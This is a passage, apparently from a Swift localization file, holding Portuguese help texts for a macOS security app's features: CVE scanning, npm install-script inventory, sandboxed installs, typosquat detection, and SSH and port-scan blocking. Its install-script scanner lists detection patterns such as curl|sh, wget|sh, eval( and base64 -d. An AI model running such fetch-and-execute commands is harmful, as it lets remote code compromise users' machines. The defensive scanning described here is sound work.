                • Abrir: Proteção contra malware → «🔑 Auditar manualmente fugas de segredos/chaves de API…», ou a ferramenta MCP `audit_secrets` (com `text` ou `path`).
                • Método: expressões regulares mais uma pontuação de entropia de Shannon. Os valores detetados são mostrados mascarados.
                • Análise de pasta: `.git`, `node_modules`, `target`, `vendor`, `dist`, `build`, `__pycache__` e `venv` são ignorados automaticamente, tal como ficheiros com mais de 2 MB e ficheiros binários.
                • Aviso de permissão: escolher uma pasta protegida como Ambiente de Trabalho ou Transferências mostra primeiro um aviso único a explicar porque é necessário o acesso e que a análise é Zero Telemetry, antes do pedido do macOS.
                • `audit_secrets` tem, para um caminho de diretório, o argumento booleano opcional `include_build_output`. A análise recursiva da pasta não lê dist nem build, para não reportar duas vezes o código gerado; os ficheiros que um site publica ficavam por isso sem verificação. Com `include_build_output` em true lê também as pastas dist, build, out, .next/static, .output/public, .svelte-kit/output, public e static do projeto (ou a própria pasta se não existir nenhuma) e procura chaves de API, chaves privadas e chaves de criptoativos incorporadas, JWT e source maps (ficheiros .map) que não devem estar em produção, e acrescenta `buildOutput` ao resultado. Um valor encontrado só é mostrado com os 4 primeiros carateres e o comprimento. Os limites são 5 MB por ficheiro, 200 MB no total e 20 000 ficheiros. Uma ligação simbólica só é seguida se ficar dentro da pasta.
                • Executa-se numa thread em segundo plano sem bloquear a interface. Nada é enviado para lado nenhum.
                """,
                recommendation: "Use-a antes de publicar um repositório ou de colar código num chat de IA."
            ),
            LocalizedEntry(
                id: "feat_package_cve_scan",
                title: "Verificação de CVE de pacotes (Homebrew + 7 ecossistemas, incluindo npm / PyPI / crates.io, Zero Telemetry)",
                summary: "Compara os pacotes Homebrew instalados e os ficheiros de bloqueio de dependências nas pastas de projeto que escolher com mapas de CVE conhecidas guardados no dispositivo. A própria verificação não efetua qualquer pedido de rede. Disponível na edição gratuita.",
                details: """
                • Abrir: Proteção contra malware → «📦 Verificação de CVE de pacotes (Homebrew)…». Para dependências, adicione pastas de projeto no separador Dependências.
                • Homebrew: `brew list --versions` é comparado com uma tabela de fórmula para CPE gerada a partir de dados reais da NVD. Os resultados têm um nível de confiança: confirmed (tabela verificada) ou gray (correspondência de palavra-chave não verificada que pode ser um falso positivo).
                • Dependências: analisa package-lock.json / requirements.txt / Pipfile.lock / poetry.lock / Cargo.lock / Gemfile.lock / composer.lock / go.sum / pom.xml e compara-os com mapas de CVE conhecidas para npm, PyPI, crates.io, RubyGems, Packagist, Go e Maven (do OSV.dev, CVSS 7,0 ou superior).
                • Distribuição de dados: os mapas de CVE são obtidos aproximadamente uma vez por semana a partir de um manifesto assinado, apenas em receção. Antes de serem obtidos, mostram-se como ainda não descarregados e não detetam nada.
                • Ferramentas MCP: `run_package_cve_scan` (Homebrew) e `run_package_cve_scan_languages` (dependências, argumento `watchedFolders`).
                • Quando nada foi verificado: sem Homebrew, com um brew que falha ou sem pacotes, a janela mostra um «nada foi verificado» cinzento em vez do «nada encontrado» verde (homebrewInventory de `run_package_cve_scan` é brew_missing ou brew_failed). Se a atualização dos dados CVE falhar, a janela e o menu mostram a última atualização bem-sucedida e o motivo da falha, e também consta de feedUpdates em `get_guard_status`.
                • Quando as atualizações param: se o atualizador não verificou um conjunto de dados em uso durante uma semana (duas semanas para os dois mapas de CVE, que são obtidos uma vez por semana; uma verificação falhada conta como verificação), o menu mostra uma linha de aviso com o nome dos dados e quando foram verificados pela última vez. Em `get_guard_status`, a proteção signedUpdates fica off com o motivo state_stale, e esses dados têm stale: true em feedUpdates. São o mapa de CVE de pacotes e as regras web, a lista de ligações enquanto as atualizações automáticas da proteção de links estiverem ativas (Pro) e o mapa de CVE da análise ativa enquanto a análise ativa estiver ativada. Reiniciar o RoamSwitch verifica de imediato. Dados nunca verificados não contam como parados; as janelas mostram «Ainda não foi atualizado».
                • Verificação automática (Pro, ativa por predefinição): sem abrir a janela nem usar MCP, quando a escrita num lockfile de uma pasta de projeto registada acalma, logo após o arranque e uma vez por dia, verifica se as dependências têm uma vulnerabilidade cuja exploração a CISA confirmou (KEV) ou cujo EPSS é 0,9 ou mais e que nenhuma aceitação em vigor cobre, e avisa-o (os mapas CVE e a lista KEV mudam diariamente, por isso um lockfile inalterado pode passar a ser afetado). Nada é enviado. Uma notificação por verificação; o que já foi comunicado não se repete (volta a ser comunicado se for corrigido e regressar). Um ecossistema sem mapa CVE é considerado não verificado e não diz nada, e enquanto não houver pastas registadas não faz nada (motivo no_folders_registered). Desative-a com «Verificar automaticamente as vulnerabilidades das dependências (Pro)» no menu; o seu estado é dependencyWatch em `get_guard_status`. A edição Linux tem a mesma função (quem a faz é o daemon, sem distinção Pro).
                • O próprio Node.js: também se verifica o Node.js que não pertence nem ao Homebrew nem ao MacPorts (instalador oficial, nvm, fnm, Volta, asdf, mise ou n, um tarball em /opt e semelhantes). A versão é lida sem executar o binário, acrescentada à lista do Homebrew como `node <versão>` e comparada com as linhas node do mesmo mapa. Num Mac sem Homebrew, o que for encontrado conta na mesma como verificado.
                • O próprio PHP: também se verifica o PHP que não pertence nem ao Homebrew nem ao MacPorts (MAMP, XAMPP, um tarball ou uma compilação a partir do código-fonte em /usr/local ou /opt, phpbrew, asdf, phpenv ou mise). A versão é lida sem executar o binário, acrescentada à lista do Homebrew como `php <versão>` e comparada com as linhas php do mesmo mapa.
                • Nível: cada constatação no resultado MCP tem tier (kev = na lista KEV da CISA, epss_high = EPSS de 0,9 ou mais, info = o resto). `format: "sarif"` devolve SARIF 2.1.0.
                """,
                recommendation: "Execute a verificação do Homebrew regularmente, registe os projetos ativos no separador Dependências, e atualize prontamente os pacotes com CVE graves."
            ),
            LocalizedEntry(
                id: "feat_lockfile_tamper_guard",
                title: "Monitorização de adulteração de lockfiles de dependências (Lockfile FIM, Pro)",
                summary: "Monitoriza continuamente package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json através de uma linha de base SHA-256, detetando adulteração externa via CI ou cadeia de fornecimento. Apenas Pro.",
                details: """
                • Como abrir: alterne a partir do item da barra de menus «🔔/✅ Monitorizar periodicamente a adulteração de lockfiles de dependências (Pro)».
                • Ficheiros monitorizados: as mesmas pastas de projeto registadas no separador «Dependências» da verificação de CVE de pacotes — sem lista de pastas separada.
                • Deteção: diferença de linha de base SHA-256 via CryptoKit, com deteção quase em tempo real por FSEvents mais uma verificação de reserva a cada hora.
                • Urgência da notificação: se o npm/yarn/pnpm estiver em execução no momento da deteção, isso é registado no histórico de notificações com um alerta silencioso; caso contrário, é um alerta crítico normal. A deteção em si nunca é omitida em nenhum dos casos.
                • Desativado automaticamente em caso de perda da licença Pro.
                • Aceitar alterações: a referência nunca avança sozinha. Para uma alteração feita por si (por exemplo, npm install), escolha «Atualizar a referência dos ficheiros de bloqueio para o estado atual…» na barra de menus para que o estado atual passe a ser a referência. As alterações já notificadas ficam guardadas, pelo que a mesma notificação não se repete após reiniciar a app.
                • Sem nenhuma pasta registada, nada é vigiado. O item do menu mostra «Sem pastas para vigiar» e a proteção está off em `get_guard_status` (motivo no_folders_registered). Registe as pastas dos projetos em «Verificação de CVE de pacotes».
                """,
                recommendation: "Registe os projetos importantes no separador «Dependências» da verificação de CVE de pacotes e deixe esta funcionalidade ativa (predefinida quando o Pro está ativo)."
            ),
            LocalizedEntry(
                id: "feat_package_lifecycle_script_scan",
                title: "Inventário de scripts de instalação (scripts de ciclo de vida package.json do npm, Pro)",
                summary: "Lista os scripts preinstall/install/postinstall/prepare declarados pelos ficheiros package.json em node_modules. Destina-se a revelar código executado incondicionalmente durante o npm install — não é um veredito de ameaça. Apenas Pro.",
                details: """
                • Como abrir: menu «Proteção contra malware» → «📦 Verificação de CVE de pacotes (Homebrew)…» → separador «Scripts de instalação (npm) (Pro)». Analisa as mesmas pastas de projeto do separador «Dependências».
                • Âmbito: um nível abaixo de node_modules (mais um nível adicional para pacotes @scope/). Nunca desce ao node_modules próprio de um pacote.
                • Marcação apenas informativa: os comandos que correspondem a curl|sh, wget|sh, eval(, base64 -d ou node -e recebem um emblema ⚠️ — uma heurística leve, não um veredito; muitos scripts legítimos (compilações de módulos nativos, etc.) também correspondem.
                • Sem qualquer ligação de rede, e nada é executado — um inventário puramente estático.
                • Diferença em relação ao estado revisto: ao premir «Marcar o estado atual como revisto», regista-se o estado atual dos pacotes (os comandos dos scripts só como hashes, e se um pacote inclui código compilado). A partir da listagem seguinte, são mostrados os pacotes que entretanto ganharam código executado na instalação: um script adicionado, um script cujo comando mudou, código compilado adicionado (`binding.gyp`, `.node`, `.so`, `.dylib`, `.dll` ou um executável) e um pacote novo que traz algum destes elementos. Os scripts e pacotes que já não existem não são mostrados. Só uma pessoa pode marcar o estado como revisto; nem a listagem nem a ferramenta MCP o fazem (o resultado MCP inclui `drift` e `baselineAcceptedAt`). O registo fica em `~/Library/Application Support/RoamSwitch/package_install_baseline.json` (modo 0600).
                • Ferramenta MCP: `run_package_lifecycle_script_scan` (argumento `watchedFolders`, apenas Pro).
                • Verificação automática (Pro, ativada por predefinição): sem usar a janela nem o MCP, a app verifica por si própria as pastas de projeto registadas quando package.json, um lockfile ou node_modules/.package-lock.json muda e volta a sossegar, logo após o arranque e uma vez por dia. Procura aumento do código executado na instalação e nomes de dependências parecidos com pacotes conhecidos, e notifica-o (sem rede, nada é executado). Uma pasta sem estado confirmado não é comparada; é avisado uma única vez para a rever e registar. Só uma pessoa pode marcar um estado como confirmado; a verificação automática nunca altera esse registo. Um item do menu desativa-a.
                """,
                recommendation: "Para qualquer script assinalado com ⚠️, verifique se o pacote realmente precisa dele — preste especial atenção aos scripts postinstall de pacotes pouco conhecidos."
            ),
            LocalizedEntry(
                id: "feat_npm_audit_signatures",
                title: "Verificação de assinaturas/proveniência npm (npm audit signatures, opcional, Pro)",
                summary: "Contacta o registo npm para verificar as assinaturas/proveniência dos pacotes instalados. A única funcionalidade do RoamSwitch que comunica com npmjs.com — desativada por predefinição, requer ativação explícita e confirmação em cada execução. Apenas Pro.",
                details: """
                • Como ativar: o interruptor «Ativar a verificação de assinaturas npm» no separador «📦 Verificação de CVE de pacotes» → «Verificação de assinaturas npm (opcional) (Pro)». Isto apenas desbloqueia o botão «Executar auditoria» de cada pasta de projeto — nunca envia nada por si só. Cada execução é confirmada com «Contactar o registo npm?».
                • O que faz: executa `npm audit signatures` com a pasta alvo como diretório de trabalho, contactando o registo npm (registry.npmjs.org). É a única funcionalidade do RoamSwitch que comunica com npmjs.com.
                • Saída: a saída do próprio comando npm é apresentada tal como é (nunca interpretada manualmente). Um código de saída diferente de zero, ou termos como «invalid»/«missing registry signature» na saída, recebem uma marca de atenção leve.
                • Se o comando npm não for encontrado, aparece uma mensagem a sugerir a instalação do Node.js/npm.
                • Ferramenta MCP: `run_npm_audit_signatures` (argumento `directory`, com dupla verificação Pro mais o interruptor opcional). `directory` só é aceite dentro de uma pasta de projeto registada no RoamSwitch. O npm é executado com o registo fixado em registry.npmjs.org, ignorando a configuração npm do utilizador/projeto, com um limite de 90 segundos.
                """,
                recommendation: "Ative apenas para uma auditoria de dependências antes de um deployment ou ao investigar uma suspeita de comprometimento da cadeia de fornecimento — não precisa de estar sempre ativo."
            ),
            LocalizedEntry(
                id: "feat_npm_sandboxed_install",
                title: "Instalação npm/pnpm em sandbox (roamswitch-npm, Pro)",
                summary: "Um wrapper de intervenção real — não apenas deteção — que confina apenas a execução dos scripts preinstall/install/postinstall/prepare dentro de uma sandbox sem acesso à rede (sandbox-exec), executando realmente a instalação em seu nome. Apenas Pro.",
                details: """
                • Como ativar: o botão «Instalar» em «📦 Verificação de CVE de pacotes» → «Instalação em sandbox (npm/pnpm) (Pro)» coloca o wrapper de linha de comandos `roamswitch-npm` em ~/Library/Application Support/RoamSwitch/bin/.
                • Fluxo em duas fases: ① A fase de download executa `npm install --ignore-scripts` / `pnpm install --ignore-scripts` normalmente, com acesso à rede. ② A fase de scripts executa `npm rebuild` / `pnpm rebuild` (além de `run prepare` se a raiz declarar um) sob um perfil sandbox-exec com `(deny network-outbound)`.
                • Mecanismo de sandbox: a versão Linux usa bwrap para restringir o sistema de ficheiros; como o macOS não tem uma tecnologia equivalente, é usado em vez disso um bloqueio de rede, verificado em hardware real (`(allow default)` + `(deny network-outbound)`). As leituras/escritas de ficheiros e o lançamento de processos-filho não são restringidos.
                • Alias de shell: podem ser acrescentadas duas linhas de alias que encaminham `npm`/`pnpm` através do wrapper ao ficheiro de configuração da sua shell (opcional, apenas acrescentado — o conteúdo existente não é alterado).
                • Pré-visualização: antes de executar, pode listar os scripts de ciclo de vida da pasta do projeto (o mesmo scanner usado em «Inventário de scripts de instalação»).
                • Se o sandbox-exec não estiver disponível ou falhar, nunca há um recuo silencioso para uma execução sem sandbox. O yarn não é suportado. Não existe ferramenta GTK/MCP — é uma ferramenta de linha de comandos usada a partir de um terminal.
                """,
                recommendation: "Para projetos que contenham pacotes pouco familiares, ou projetos obtidos de fontes externas, utilize `roamswitch-npm install` em vez de um npm/pnpm install habitual."
            ),
            LocalizedEntry(
                id: "feat_typosquat_guard",
                title: "Deteção de typosquatting (npm/pnpm package.json, Pro)",
                summary: "Compara os nomes de dependências do package.json com uma lista de pacotes npm populares por distância de edição (Levenshtein 1-2), assinalando possível typosquatting como expres→express ou loadash→lodash. A própria aplicação não estabelece qualquer ligação de rede para isto. Apenas Pro.",
                details: """
                • Âmbito: apenas as dependencies/devDependencies/optionalDependencies próprias do projeto no package.json (peerDependencies fica fora do âmbito). O node_modules (dependências transitivas já instaladas) também fica deliberadamente fora do âmbito — um erro de digitação é introduzido no momento em que uma pessoa adiciona uma dependência ao package.json.
                • Lógica de comparação: uma implementação DP padrão da distância de Levenshtein compara cada nome de dependência com uma lista de pacotes npm populares. Os pacotes com âmbito (`@scope/pkg`) são comparados pelo nome base (`pkg`). Os candidatos cuja diferença de comprimento seja superior a 2 são ignorados por um pré-filtro económico. O limiar é uma distância de edição até 2 para nomes populares com 8 ou mais carateres, apenas distância 1 para nomes mais curtos.
                • Comparação sem a terminação js: um nome de dependência que termina em `js` ou `.js` (nodemonjs, zustand.js) também é comparado, sem essa terminação, com cada nome popular sem a sua (a terminação faz a distância simples ultrapassar o limite). Só o nome verificado tem de ter a terminação: um `chart` ou `core` verdadeiro não é tratado como imitação de `chart.js` ou `core-js`. Os nomes que terminam em `-js` ou `_js` (postcss-js) ficam de fora desta segunda comparação.
                • Como a lista se mantém atualizada: a lista de nomes de pacotes populares com que compara é distribuída pelo `PackageCveMapUpdater` através do mesmo manifesto (obtido aproximadamente uma vez por semana), apenas de receção e assinado com Ed25519 dos mapas de CVE (uma semente incorporada em tempo de compilação mais uma substituição de dois níveis, preferindo a que tiver o `mapVersion` mais recente). A lista pode ser atualizada sem esperar por uma nova versão da aplicação.
                • Informação de referência, não um veredito — uma lista de permissões conhecida suprime alguns pacotes legítimos semelhantes (por exemplo, preact), mas não é exaustiva.
                • Como abrir: separador «📦 Verificação de CVE de pacotes» → «Deteção de typosquatting (Pro)», visando as mesmas pastas de projeto que o separador «Dependências». MCP: `run_typosquat_scan` (argumento `watchedFolders`, apenas Pro).
                • Verificação automática (Pro, ativada por predefinição): sem usar a janela nem o MCP, a app verifica por si própria as pastas de projeto registadas quando package.json, um lockfile ou node_modules/.package-lock.json muda e volta a sossegar, logo após o arranque e uma vez por dia. Procura aumento do código executado na instalação e nomes de dependências parecidos com pacotes conhecidos, e notifica-o (sem rede, nada é executado). Uma pasta sem estado confirmado não é comparada; é avisado uma única vez para a rever e registar. Só uma pessoa pode marcar um estado como confirmado; a verificação automática nunca altera esse registo. Um item do menu desativa-a.
                """,
                recommendation: "Volte a verificar qualquer dependência assinalada com ⚠️ para um erro de digitação real — preste especial atenção a nomes de pacotes pouco familiares."
            ),
            LocalizedEntry(
                id: "feat_dependency_source_scan",
                title: "Verificação das origens das dependências (pip / npm, Pro)",
                summary: "Lê os ficheiros do projeto e procura definições que permitem a confusão de dependências (um pacote público toma o lugar de um privado com o mesmo nome): extra-index-url do pip e âmbitos do npm vindos de um registo privado que nenhum .npmrc fixa.",
                details: """
                • O que indica: ① `pip_extra_index_url` — uma linha `--extra-index-url` / `extra-index-url` em requirements*.txt, pip.conf, pyproject.toml ou uv.toml. O pip consulta essa origem e o PyPI e escolhe a versão mais alta, por isso um pacote público com o mesmo nome e versão superior ganha. ② `npm_scope_not_pinned` — um ficheiro de bloqueio do npm (package-lock.json, npm-shrinkwrap.json, yarn.lock v1, pnpm-lock.yaml) resolve pacotes de um @âmbito a partir de um registo que não é o npmjs.org, e nenhum .npmrc do projeto, das pastas acima até à pasta registada ou da pasta pessoal associa esse âmbito com `@âmbito:registry=`.
                • O que não faz: não pergunta a nenhum registo se um nome está livre, não envia pedidos de rede e não executa nada. Um resultado é um aviso sobre uma definição, não prova de um ataque; uma origem privada que seja o único local onde esses nomes existem também é listada. As credenciais dentro de um URL são descartadas; só o anfitrião é mostrado.
                • Não abrangido: pacotes npm sem âmbito de um registo privado (nenhuma chave do .npmrc os pode fixar), ficheiros de bloqueio do yarn Berry (não registam a origem), origens do Poetry, uv `[[tool.uv.index]]` e URL de índice que não sejam http(s).
                • Como abrir: separador «📦 Verificação de CVE de pacotes» → «Origens das dependências (Pro)», visando as mesmas pastas de projeto que o separador «Dependências». MCP: `run_dependency_source_scan` (argumento `watchedFolders`, apenas Pro).
                """,
                recommendation: "No pip, é preferível um único `--index-url` para um índice privado que espelhe o PyPI em vez de `--extra-index-url`. No npm, adicione `@âmbito:registry=<o seu registo>` ao .npmrc do projeto para cada âmbito privado."
            ),
            LocalizedEntry(
                id: "feat_port_scan_guard",
                title: "Deteção de varrimento de portas de entrada (bloqueio automático, Pro)",
                summary: "Deteta e notifica sobre um IP de origem que contactou muitas portas diferentes (15 ou mais) num curto espaço de tempo (5 minutos) — a assinatura clássica de ferramentas de reconhecimento como nmap/masscan. Uma origem de varrimento detetada é automaticamente bloqueada durante 10 minutos por predefinição. Apenas Pro.",
                details: """
                • Como funciona: o helper privilegiado monitoriza os registos do pf (packet filter) através de `tcpdump -i pflog0` e assinala um IP de origem que alcança portas de destino diferentes suficientes numa janela curta. A deteção baseia-se exclusivamente em registos; nunca altera nem inspeciona o próprio tráfego. Corresponde ao `port_scan_detect.rs` da edição Linux (nftables `log` + `journalctl`).
                • Bloqueio automático: uma origem de varrimento detetada é adicionada a uma regra do pf e bloqueada durante 10 minutos por predefinição através do `PFRulesetCoordinator`. O bloqueio automático pode ser ativado/desativado independentemente da própria funcionalidade de deteção.
                • Notificações: é enviada uma notificação do macOS em cada deteção (e bloqueio), também registada na linha cronológica de incidentes unificada.
                • Como abrir: barra de menus → “Monitor de portas e dispositivos” → “🔍 Deteção de varrimento de portas de entrada (Pro)”. Tanto a ativação como a desativação passam por uma caixa de confirmação. Liga-se automaticamente na ativação da Pro (a escolha de a desligar é mantida). Enquanto a ferramenta auxiliar privilegiada não estiver aprovada, nada acontece; arranca sozinha depois de aprovada. Apenas o bloqueio automático pode ser desligado em separado, com “Bloquear automaticamente as origens de varrimento de portas de entrada (10 min)” no mesmo menu.
                """,
                recommendation: "Não existe uma lista de permissões por IP, e um bloqueio é levantado automaticamente ao fim de 10 minutos. Se executar regularmente uma ferramenta de varrimento legítima em casa ou no trabalho (inventário de ativos, varrimento de vulnerabilidades, etc.), considere desativar o bloqueio automático (mantendo apenas a deteção/notificação) enquanto esta é executada, para evitar bloqueios repetidos por falsos positivos."
            ),
            LocalizedEntry(
                id: "feat_ssh_guard",
                title: "Deteção e bloqueio de força bruta SSH (Pro)",
                summary: "Só lê o registo do sshd enquanto o início de sessão remoto (SSH) está ativado, deteta as origens que falham o início de sessão muitas vezes em pouco tempo e avisa-o. Por predefinição, bloqueia as novas ligações SSH dessa origem durante uma hora (4 vezes mais a cada reincidência, até 7 dias). Apenas Pro.",
                details: """
                • Como funciona: o assistente com privilégios lê as linhas do sshd através de `log stream` (o registo unificado). Num Mac com o início de sessão remoto desativado não se lê nada (uma vez por minuto apenas verifica se o serviço está carregado). Como o nome de utilizador de uma linha é escolhido pelo atacante, o assistente não interpreta as linhas por si: fá-lo um processo separado com privilégios reduzidos. O endereço de origem é lido do fim da linha (a parte que o próprio sshd escreve), pelo que um endereço falso colocado num nome de utilizador não pode fazer com que um terceiro seja bloqueado. As linhas escritas por algo que não seja o sshd (por exemplo `logger -t sshd`) são ignoradas.
                • Falhas contadas: `Failed password`, `Invalid user`, desligação antes da autenticação e `maximum authentication attempts exceeded`. A mesma tentativa aparece em várias linhas e não é contada duas vezes; `Failed publickey` não conta. Predefinição: 6 em 10 minutos. O IPv6 é contado por /64.
                • Bloqueio: uma regra do pf descarta apenas as novas ligações (SYN) às portas SSH (22 e qualquer Port do sshd_config). As sessões já estabelecidas não são cortadas. O gateway, o DNS e o endereço deste próprio Mac nunca são bloqueados. O bloqueio é gerido à parte do bloqueio por varrimento de portas, do kill switch de VPN e do bloqueio de portas, para que nenhum quebre o outro. Nunca inicia um isolamento de rede (Air-Gap). Os bloqueios expirados são levantados por uma limpeza a cada minuto, pelo que um bloqueio pode durar até um minuto a mais.
                • Exclusões: as origens da sua lista de exclusão (IP/CIDR), as que têm uma ligação SSH aberta neste momento e as que iniciaram sessão com chave pública nos últimos 30 dias nunca são bloqueadas. Num Mac onde corra o fail2ban, o sshguard ou o DenyHosts, o bloqueio fica a cargo deles e só é notificado.
                • Notificações: apenas quando uma origem é bloqueada e quando um início de sessão é bem-sucedido a partir de uma origem que vinha a falhar (crítico; a sessão não é cortada), agrupadas por origem. Uma única falha nunca notifica. Os inícios de sessão (Accepted) são registados com origem, conta, método de autenticação e impressão digital da chave (os últimos 200) e também alimentam a pista das notificações de adulteração de ficheiros do sistema. ATT&CK: T1110.
                • Como abrir: barra de menus → «Monitor de portas e dispositivos» → «🔑 Deteção e bloqueio de força bruta SSH (Pro)». Os limites, a lista de exclusão e a lista de origens bloqueadas (com libertação) estão em «Definições do bloqueio de força bruta SSH…». Ativa-se automaticamente ao ativar o Pro (a decisão de o desativar é respeitada). MCP: `get_ssh_guard_incidents` (só de leitura).
                • Limitar as origens SSH (Pro, desativado por predefinição): em «Definições do bloqueio de força bruta SSH…», «Limitar as origens SSH» recebe os endereços IP ou intervalos permitidos (IPv4 e IPv6, aceita CIDR, até 64 linhas). Quando está ativo, o pf recusa novas ligações (SYN) às portas SSH vindas de qualquer origem que não conste da lista. As sessões já abertas não são cortadas. Este Mac e o loopback são permitidos sem constarem da lista. O assistente com privilégios recusa a ativação se a lista estiver vazia ou se uma sessão aberta neste momento não constar dela (a verificação da app não é aceite sem mais). Se a regra não carregar no pf, não é apresentada como ativa. As ligações através de uma VPN (como o Tailscale) são avaliadas pelo endereço de origem: adicione o intervalo necessário (100.64.0.0/10 para o Tailscale). O estado regressa após reiniciar o assistente e o Mac, e uma Port acrescentada ao sshd_config é acompanhada em menos de um minuto. Não é acrescentada nenhuma regra pass, por isso não atravessa um kill-switch de VPN. É uma regra à parte dos bloqueios por força bruta e não se afetam. Se o Pro terminar, não é removida automaticamente; pode sempre removê-la com «Remover o limite».
                """,
                recommendation: "Se o seu próprio endereço muda quando viaja, inicie antes sessão uma vez com chave pública ou ponha o intervalo na lista de exclusão, para não ser bloqueado por engano. Se for bloqueado, liberte a origem a partir da lista na janela de definições. Deixar a autenticação por palavra-passe e usar só chave pública torna a força bruta inútil."
            ),
            LocalizedEntry(
                id: "feat_sensor_pairing",
                title: "Emparelhar RoamSwitch Sensor (código de emparelhamento, Pro)",
                summary: "Gere o emparelhamento de confiança mútua com um produto separado, o “RoamSwitch Sensor” (um hub de auditoria ativa dedicado), na mesma LAN. Utiliza um fluxo de emparelhamento ativo através de um código emitido pelo Sensor — sem deteção automática mDNS, uma vez que se assume que o Sensor opera com um IP fixo. Apenas Pro.",
                details: """
                • Como funciona: gera e mantém persistentemente o próprio par de chaves Ed25519 deste dispositivo. Para emparelhar, este dispositivo liga-se ao listener TCP do Sensor (porta 50543) com um código de emparelhamento de utilização única emitido pelo operador do Sensor (expira 10 minutos após a emissão), juntamente com o endereço/nome de anfitrião deste dispositivo. Se o código for válido, o Sensor adiciona a chave pública deste dispositivo à sua lista de confiança.
                • Solicitar uma auditoria: após o emparelhamento, “Solicitar auditoria ao Sensor” pede ao Sensor que execute uma auditoria ativa (verificação de acessibilidade). Como o Sensor gera os resultados de forma assíncrona, o próprio processo auxiliar privilegiado, sempre ativo, deste dispositivo consulta o resultado a cada 5 minutos, até 5 vezes. Os resultados obtidos também são guardados neste dispositivo e apresentados em “Resultados de auditoria” no ecrã de definições.
                • Como abrir: barra de menus → “Monitor de portas e dispositivos” → “🔍 Emparelhar RoamSwitch Sensor…”. Mostra a chave pública/endereço deste próprio dispositivo (com botão de copiar), os Sensors emparelhados (com botão Desemparelhar), um formulário para introduzir o código de emparelhamento e a lista de resultados de auditoria.
                • Utiliza o mesmo protocolo de controlo TCP da edição Linux (`roamswitch-core::sensor_pairing`) — porta 50543, JSON delimitado por quebras de linha, assinaturas Ed25519.
                • Proteção do transporte (TLS): a API de controlo é acedida por TLS 1.3 e o certificado do Sensor só é considerado fiável através da fixação (pinning) da sua impressão digital (SHA-256 do certificado; sem validação de AC nem de nome de anfitrião). No emparelhamento, introduz manualmente a impressão digital apresentada no ecrã do próprio Sensor (nunca é obtida pela rede). O pedido de emparelhamento fica associado por assinatura a essa impressão digital e à chave deste dispositivo, pelo que um intermediário com outro certificado falha. Se o Sensor regenerar o certificado (tls rotate), as ligações são recusadas; volte a fixar com «Registar / atualizar impressão digital» usando o novo valor do ecrã do Sensor (nunca automático). Um Sensor emparelhado antes da fixação existir continua a usar texto simples (com um aviso na janela); se o TLS falhar, não há recurso automático a texto simples.
                """,
                recommendation: "Utilize apenas um código de emparelhamento efetivamente emitido a partir do ecrã de operador de um Sensor configurado por si. Se lhe pedirem para introduzir um código desconhecido, não emparelhe — consulte antes quem administra a rede."
            ),
            LocalizedEntry(
                id: "feat_security_health_checker",
                title: "Auditoria de segurança Mac (pontuação e passos de correção)",
                summary: "Verifica o Mac em áreas como o reforço do sistema, a defesa de rede, a autenticação e o controlo de acesso, a exposição de portas, a proteção contra malware e a defesa física de dispositivos, e mostra uma pontuação de 0 a 100, uma nota, e os passos para corrigir cada ponto não aprovado. Disponível na edição gratuita.",
                details: """
                • Reforço do sistema: 1. FileVault, 2. SIP (Proteção da Integridade do Sistema), 3. Gatekeeper, 4. atualizações de segurança automáticas, 5. Apple XProtect, 6. cópia de segurança (a última cópia do Time Machine tem no máximo 7 dias; a restauração não é testada).
                • Defesa de rede: 7. firewall do macOS, 8. modo furtivo, 9. robustez da cifragem Wi-Fi, 10. monitor de falsificação de ARP, 11. fixação ARP da gateway, 12. deteção automática de proxy (WPAD / PAC).
                • Autenticação e controlo de acesso: 13. configuração de início de sessão SSH remoto (início de sessão root desativado, apenas autenticação por chave), 14. escalonamento de privilégios sudo (verificação `NOPASSWD`), 15. ficheiros de credenciais de agentes de IA.
                • Serviços e exposição de portas: 16. portas expostas.
                • Proteção contra malware e descargas: 17. Proteção Web e E-mail, 18. Proteção contra ameaças DNS, 19. proteção contra phishing e links maliciosos (aviso de site fraudulento do Safari).
                • Portas físicas e dispositivos: 20. Proteção física da porta contra USB não autorizado / BadUSB, 21. proteção de ligação de acessórios do macOS.
                • Não aplicável: a firewall e o modo furtivo numa rede fidedigna, o SSH quando o início de sessão remoto está desativado, e a verificação sudo antes de ligar o auxiliar são excluídos da pontuação.
                • 22. Certificados de confiança adicionados (autoridades de certificação) (`trust_anchors`, defesa de rede): lê `security dump-trust-settings` para o domínio do utilizador e o domínio do administrador. Um certificado só tem definições de confiança aí quando uma pessoa, um administrador ou um perfil as definiu, por isso os certificados listados são os que alguém adicionou. As raízes da própria Apple não são contadas, nem um certificado cujo resultado de confiança é «deny» (desconfiança). Se o nome de um certificado adicionado parecer uma ferramenta de interceção (mitm, proxy, charles, fiddler, burp, portswigger, zscaler, netskope, squid, inspection, sslsplit), a verificação falha e nomeia-o (no máximo 3 nomes). Qualquer outro certificado adicionado (uma raiz de empresa, mkcert) é mostrado como informação e a verificação é aprovada (sem problema se os configurou você). Se o comando não puder ser lido, a verificação fica «não foi possível verificar». Porquê: um proxy que lê o tráfego cifrado, palavras-passe e chaves de API incluídas, precisa que o Mac confie na sua autoridade de certificação. O que não vê: um certificado que uma aplicação traz para si e quando um certificado foi adicionado; um novo não é notificado quando aparece. Cobertura de deteção: T1553.004 (parcial). Não altera nada e não envia nada.
                • 23. Vulnerabilidades com elevada probabilidade de exploração (software instalado) (`package_cve_exposure`, reforço do sistema): verifica os pacotes do Homebrew e o PHP. Os pacotes do Homebrew lidos com `brew list --versions` são comparados com os dados assinados de CVE conhecidos (para o Homebrew) que o atualizador entrega e com a lista KEV da CISA que chega todos os dias. Não passa se uma vulnerabilidade confirmada como explorada pela CISA (KEV), ou com EPSS de 90% ou mais, permanecer numa versão afetada, e indica o nome do pacote e o número do CVE (até 3 na linha de estado). Os resultados cobertos por uma aceitação de risco ainda válida não contam. No PHP, lê a versão dos executáveis do Homebrew, MAMP, Herd e PATH e as definições de php.ini, FPM e Apache. O PHP não passa com uma versão anterior à correção (as duas vulnerabilidades críticas CVE-2026-109618 e CVE-2026-109619; corrigidas em 8.2.35, 8.3.36, 8.4.27 e 8.5.12; 8.1 e anteriores não têm correção) ou com as condições de CVE-2026-115560 (uma definição php_binary ou php_serialize, código da aplicação que a altera com ini_set() e upload_progress ativo, tudo ao mesmo tempo; ainda sem correção). Os avisos de gravidade média ou inferior, como mod_php ou upload_progress ativo, não o fazem falhar. Um php do Homebrew que consta dos dados é contado pelos dados, não duas vezes. Os executáveis do PHP só são iniciados para mostrar a versão. Sem ligação à rede. O resultado é guardado durante 30 minutos; se não terminar em 20 segundos, 